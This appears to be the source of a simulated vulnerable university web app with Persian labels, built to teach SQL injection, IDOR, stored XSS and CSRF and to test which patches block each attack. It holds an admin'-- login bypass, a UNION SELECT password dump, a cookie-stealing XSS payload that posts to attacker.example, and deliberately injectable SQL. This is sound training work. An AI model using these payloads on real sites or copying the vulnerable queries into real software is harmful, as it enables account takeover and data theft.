import { runSql, SqlError, type Db } from './minisql'

export type Config = {
  parameterized: boolean
  encodeOutput: boolean
  csp: boolean
  ownerCheck: boolean
  csrfToken: boolean
  sameSite: 'None' | 'Lax'
  httpOnly: boolean
  genericErrors: boolean
}

export const VULNERABLE: Config = { parameterized: false, encodeOutput: false, csp: false, ownerCheck: false, csrfToken: false, sameSite: 'None', httpOnly: false, genericErrors: false }
export const SECURE: Config = { parameterized: true, encodeOutput: true, csp: true, ownerCheck: true, csrfToken: true, sameSite: 'Lax', httpOnly: true, genericErrors: true }

export type User = { id: number; name: string; pass: string; role: 'admin' | 'teacher' | 'student' }
export type Grade = { id: number; owner: string; course: string; score: number }
export type Comment = { id: number; author: string; text: string }

export type GoalId = 'adminBypass' | 'otherGrade' | 'dumpUsers' | 'errorLeak' | 'cookieStolen' | 'emailHijack'
export type Goals = Record<GoalId, boolean>

export const GOALS: { id: GoalId; label: string; hint: string }[] = [
  { id: 'errorLeak', label: 'ساختار پایگاه داده را از پیام خطا بفهمید', hint: 'در جست‌وجو فقط یک آپستروف وارد کنید.' },
  { id: 'adminBypass', label: 'بدون دانستن رمز به‌عنوان مدیر وارد شوید', hint: 'نام کاربری admin\'-- را امتحان کنید.' },
  { id: 'dumpUsers', label: 'رمزهای جدول کاربران را از جست‌وجو بیرون بکشید', hint: 'با UNION SELECT ستون‌های همان تعداد را از جدول users بخوانید.' },
  { id: 'otherGrade', label: 'نمرهٔ دانشجوی دیگری را ببینید', hint: 'پس از ورود با حساب خودتان شناسهٔ نمره را در /grades عوض کنید.' },
  { id: 'cookieStolen', label: 'کوکی نشست سارا را با XSS ذخیره‌شده بدزدید', hint: 'در نظرات کدی بگذارید که document.cookie را بفرستد و سپس سارا صفحه را باز کند.' },
  { id: 'emailHijack', label: 'ایمیل سارا را با CSRF عوض کنید', hint: 'سارا را به صفحهٔ مهاجم ببرید.' }
]

export type Effect = { kind: 'blocked' | 'alert' | 'cookie' | 'cookie-empty' | 'exec'; text: string }
export type Req = { method: 'GET' | 'POST'; path: string; params: Record<string, string>; cookie?: string; origin?: string }
export type Res = { status: number; headers: Record<string, string>; body: string; setCookie?: string }

export type State = {
  users: User[]
  grades: Grade[]
  comments: Comment[]
  emails: Record<string, string>
  goals: Goals
  leaked: string[]
  sessions: Record<string, number>
}

export const SARA_COOKIE = 'sid=sara-7f3a91c2'
export const REZA_COOKIE = 'sid=reza-5d22b0e8'
const COOKIES: Record<number, string> = { 1: 'sid=adm-9c81e4', 2: 'sid=rad-31ab77', 3: SARA_COOKIE, 4: REZA_COOKIE }

export const createState = (): State => ({
  users: [
    { id: 1, name: 'admin', pass: 'Adm1n#2024', role: 'admin' },
    { id: 2, name: 'dr.rad', pass: 'rad!pass', role: 'teacher' },
    { id: 3, name: 'sara', pass: 'sara123', role: 'student' },
    { id: 4, name: 'reza', pass: 'reza123', role: 'student' }
  ],
  grades: [
    { id: 1, owner: 'sara', course: 'مبانی رایانش امن', score: 19.5 },
    { id: 2, owner: 'reza', course: 'مبانی رایانش امن', score: 14 },
    { id: 3, owner: 'sara', course: 'شبکه‌های کامپیوتری', score: 17 },
    { id: 4, owner: 'reza', course: 'شبکه‌های کامپیوتری', score: 12.5 }
  ],
  comments: [{ id: 1, author: 'dr.rad', text: 'امتحان پایان‌ترم هفتهٔ آینده است.' }],
  emails: { sara: 'sara@uni.example', reza: 'reza@uni.example', admin: 'admin@uni.example', 'dr.rad': 'rad@uni.example' },
  goals: { adminBypass: false, otherGrade: false, dumpUsers: false, errorLeak: false, cookieStolen: false, emailHijack: false },
  leaked: [],
  sessions: Object.fromEntries(Object.entries(COOKIES).map(([id, c]) => [c.slice(4), Number(id)]))
})

const dbOf = (st: State): Db => ({
  users: { cols: ['id', 'name', 'pass', 'role'], rows: st.users.map((u) => [u.id, u.name, u.pass, u.role]) },
  courses: {
    cols: ['id', 'title', 'teacher', 'visible'],
    rows: [
      [1, 'مبانی رایانش امن', 'دکتر سربازی', 1],
      [2, 'شبکه‌های کامپیوتری', 'دکتر راد', 1],
      [3, 'پایگاه داده', 'دکتر راد', 1],
      [4, 'نمرات محرمانهٔ ترم (داخلی)', 'دفتر آموزش', 0]
    ]
  }
})

export const escapeHtml = (s: string): string => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;')

const userOf = (st: State, cookie?: string): User | undefined => {
  const m = /sid=([\w-]+)/.exec(cookie ?? '')
  const id = m ? st.sessions[m[1]] : undefined
  return st.users.find((u) => u.id === id)
}

export const csrfTokenFor = (u: User): string => `tok-${u.name}-x91k`

const html = (status: number, body: string, headers: Record<string, string> = {}): Res => ({ status, headers: { 'Content-Type': 'text/html; charset=utf-8', ...headers }, body })

const cookieHeader = (cfg: Config, value: string) => `${value}; Path=/; ${cfg.httpOnly ? 'HttpOnly; ' : ''}SameSite=${cfg.sameSite}`

const sqlFailure = (cfg: Config, e: unknown, sql: string): Res => {
  const msg = e instanceof SqlError ? e.message : 'internal error'
  if (cfg.genericErrors) return html(500, '<p>خطای داخلی سرور</p>')
  return html(500, `<pre>SQL error: ${escapeHtml(msg)}\nQuery: ${escapeHtml(sql)}</pre>`)
}

export const handle = (st: State, cfg: Config, req: Req): Res => {
  const me = userOf(st, req.cookie)
  const p = req.params

  if (req.path === '/login' && req.method === 'POST') {
    const user = p.user ?? ''
    const pass = p.pass ?? ''
    const sql = cfg.parameterized ? 'SELECT id,name,role FROM users WHERE name=? AND pass=?' : `SELECT id,name,role FROM users WHERE name='${user}' AND pass='${pass}'`
    try {
      const out = runSql(dbOf(st), sql, cfg.parameterized ? [user, pass] : [])
      const row = out.rows[0]
      if (!row) return html(401, '<p>نام کاربری یا رمز عبور نادرست است.</p>')
      const u = st.users.find((x) => x.id === row[0]) as User
      if (!st.users.some((x) => x.name === user && x.pass === pass) && u.role === 'admin') st.goals.adminBypass = true
      return { ...html(200, `<p>ورود موفق: ${escapeHtml(u.name)} (${u.role})</p>`), setCookie: cookieHeader(cfg, COOKIES[u.id]) }
    } catch (e) {
      const r = sqlFailure(cfg, e, sql)
      if (!cfg.genericErrors) st.goals.errorLeak = true
      return r
    }
  }

  if (req.path === '/search' && req.method === 'GET') {
    const q = p.q ?? ''
    const sql = cfg.parameterized ? 'SELECT id,title,teacher FROM courses WHERE title LIKE ? AND visible=1' : `SELECT id,title,teacher FROM courses WHERE title LIKE '%${q}%' AND visible=1`
    try {
      const out = runSql(dbOf(st), sql, cfg.parameterized ? [`%${q}%`] : [])
      if (out.rows.some((r) => st.users.some((u) => r.some((c) => String(c) === u.pass)))) st.goals.dumpUsers = true
      const rows = out.rows.map((r) => `<tr>${r.map((c) => `<td>${escapeHtml(String(c))}</td>`).join('')}</tr>`).join('')
      return html(200, `<table><tr>${out.columns.map((c) => `<th>${escapeHtml(c)}</th>`).join('')}</tr>${rows}</table>`)
    } catch (e) {
      const r = sqlFailure(cfg, e, sql)
      if (!cfg.genericErrors) st.goals.errorLeak = true
      return r
    }
  }

  if (req.path === '/grades' && req.method === 'GET') {
    if (!me) return html(401, '<p>ابتدا وارد شوید.</p>')
    const g = st.grades.find((x) => String(x.id) === (p.id ?? ''))
    if (!g) return html(404, '<p>یافت نشد.</p>')
    if (cfg.ownerCheck && g.owner !== me.name && me.role === 'student') return html(403, '<p>اجازهٔ دسترسی به این نمره را ندارید.</p>')
    if (g.owner !== me.name) st.goals.otherGrade = true
    return html(200, `<p>${escapeHtml(g.course)} - نمرهٔ ${escapeHtml(g.owner)}: ${g.score}</p>`)
  }

  if (req.path === '/comments' && req.method === 'GET') {
    const items = st.comments.map((c) => `<li><b>${cfg.encodeOutput ? escapeHtml(c.author) : c.author}</b>: ${cfg.encodeOutput ? escapeHtml(c.text) : c.text}</li>`).join('')
    return html(200, `<h2>نظرات</h2><ul>${items}</ul>`, cfg.csp ? { 'Content-Security-Policy': "default-src 'self'; script-src 'self'" } : {})
  }

  if (req.path === '/comments' && req.method === 'POST') {
    if (!me) return html(401, '<p>ابتدا وارد شوید.</p>')
    st.comments.push({ id: st.comments.length + 1, author: me.name, text: (p.text ?? '').slice(0, 400) })
    return html(200, '<p>نظر ثبت شد.</p>')
  }

  if (req.path === '/profile' && req.method === 'GET') {
    if (!me) return html(401, '<p>ابتدا وارد شوید.</p>')
    const tok = cfg.csrfToken ? `\n<input type="hidden" name="csrf" value="${csrfTokenFor(me)}">` : ''
    return html(200, `<h2>پروفایل ${escapeHtml(me.name)}</h2><p>ایمیل: ${escapeHtml(st.emails[me.name])}</p>${tok}`)
  }

  if (req.path === '/email' && req.method === 'POST') {
    if (!me) return html(401, '<p>ابتدا وارد شوید.</p>')
    if (cfg.csrfToken && p.csrf !== csrfTokenFor(me)) return html(403, '<p>توکن CSRF نامعتبر است.</p>')
    st.emails[me.name] = (p.email ?? '').slice(0, 80)
    if (req.origin && me.name === 'sara') st.goals.emailHijack = true
    return html(200, `<p>ایمیل به ${escapeHtml(st.emails[me.name])} تغییر کرد.</p>`)
  }

  return html(404, '<p>صفحه‌ای با این نشانی نیست.</p>')
}

const CODE_RE = /<script[^>]*>([\s\S]*?)<\/script>|\son\w+\s*=\s*(?:"([^"]*)"|'([^']*)')/gi

export const analyze = (st: State, cfg: Config, res: Res): Effect[] => {
  const out: Effect[] = []
  const csp = (res.headers['Content-Security-Policy'] ?? '').includes("script-src 'self'")
  for (const m of res.body.matchAll(CODE_RE)) {
    const code = m[1] ?? m[2] ?? m[3] ?? ''
    if (csp) {
      out.push({ kind: 'blocked', text: 'مرورگر اسکریپت درون‌خطی را به‌خاطر CSP اجرا نکرد.' })
      continue
    }
    if (code.includes('document.cookie')) {
      if (cfg.httpOnly) out.push({ kind: 'cookie-empty', text: 'کد اجرا شد ولی document.cookie خالی بود، چون کوکی HttpOnly است.' })
      else {
        st.leaked.push(SARA_COOKIE)
        st.goals.cookieStolen = true
        out.push({ kind: 'cookie', text: `کوکی به سرور مهاجم رفت: ${SARA_COOKIE}` })
      }
    } else if (code.includes('alert(')) out.push({ kind: 'alert', text: 'کد مهاجم در مرورگر سارا اجرا شد و پنجرهٔ alert نشان داد.' })
    else out.push({ kind: 'exec', text: 'کد مهاجم در مرورگر سارا اجرا شد.' })
  }
  return out
}

export const victimView = (st: State, cfg: Config, path: string): { res: Res; effects: Effect[] } => {
  const res = handle(st, cfg, { method: 'GET', path, params: {}, cookie: SARA_COOKIE })
  return { res, effects: analyze(st, cfg, res) }
}

export const EVIL_ORIGIN = 'https://evil.example'

export const victimEvil = (st: State, cfg: Config, email: string): { cookieSent: boolean; res: Res } => {
  const cookieSent = cfg.sameSite === 'None'
  const res = handle(st, cfg, { method: 'POST', path: '/email', params: { email }, cookie: cookieSent ? SARA_COOKIE : undefined, origin: EVIL_ORIGIN })
  return { cookieSent, res }
}

export const XSS_PAYLOAD = `<img src=x onerror="fetch('https://attacker.example/c?='+document.cookie)">`

export const runSuite = (cfg: Config): Goals => {
  const st = createState()
  handle(st, cfg, { method: 'GET', path: '/search', params: { q: "'" } })
  handle(st, cfg, { method: 'POST', path: '/login', params: { user: "admin'--", pass: 'x' } })
  handle(st, cfg, { method: 'GET', path: '/search', params: { q: "zzz' UNION SELECT id,name,pass FROM users --" } })
  handle(st, cfg, { method: 'GET', path: '/grades', params: { id: '1' }, cookie: REZA_COOKIE })
  handle(st, cfg, { method: 'POST', path: '/comments', params: { text: XSS_PAYLOAD }, cookie: REZA_COOKIE })
  victimView(st, cfg, '/comments')
  victimEvil(st, cfg, 'evil@attacker.example')
  return st.goals
}

export type PatchKey = keyof Config

export const PATCH_KEYS: PatchKey[] = ['parameterized', 'genericErrors', 'ownerCheck', 'encodeOutput', 'csp', 'httpOnly', 'sameSite', 'csrfToken']

export const isOn = (cfg: Config, k: PatchKey) => cfg[k] === SECURE[k]

const withPatch = (cfg: Config, k: PatchKey, on: boolean): Config => ({ ...cfg, [k]: on ? SECURE[k] : VULNERABLE[k] }) as Config

const goalsOf = (g: Goals) => (Object.keys(g) as GoalId[]).filter((k) => g[k])

export type Attribution = { res: Res; blockers: PatchKey[]; gained: GoalId[] }

export const attribute = (st: State, cfg: Config, req: Req): Attribution => {
  const probe = (c: Config) => {
    const s = structuredClone(st)
    const r = handle(s, c, req)
    return { r, goals: goalsOf(s.goals) }
  }
  const before = goalsOf(st.goals)
  const res = handle(st, cfg, req)
  const gained = goalsOf(st.goals).filter((g) => !before.includes(g))
  const blockers: PatchKey[] = []
  for (const k of PATCH_KEYS) {
    if (!isOn(cfg, k)) continue
    const alt = probe(withPatch(cfg, k, false))
    const newGoal = alt.goals.some((g) => !before.includes(g)) && !gained.length
    if (newGoal || alt.r.status !== res.status || alt.r.body !== res.body) blockers.push(k)
  }
  return { res, blockers, gained }
}

export const sufficiency = (): Record<GoalId, PatchKey[]> => {
  const out = {} as Record<GoalId, PatchKey[]>
  for (const g of GOALS) out[g.id] = PATCH_KEYS.filter((k) => !runSuite(withPatch(VULNERABLE, k, true))[g.id])
  return out
}

export const necessity = (cfg: Config): Record<GoalId, PatchKey[]> => {
  const out = {} as Record<GoalId, PatchKey[]>
  for (const g of GOALS) out[g.id] = PATCH_KEYS.filter((k) => isOn(cfg, k) && runSuite(withPatch(cfg, k, false))[g.id])
  return out
}
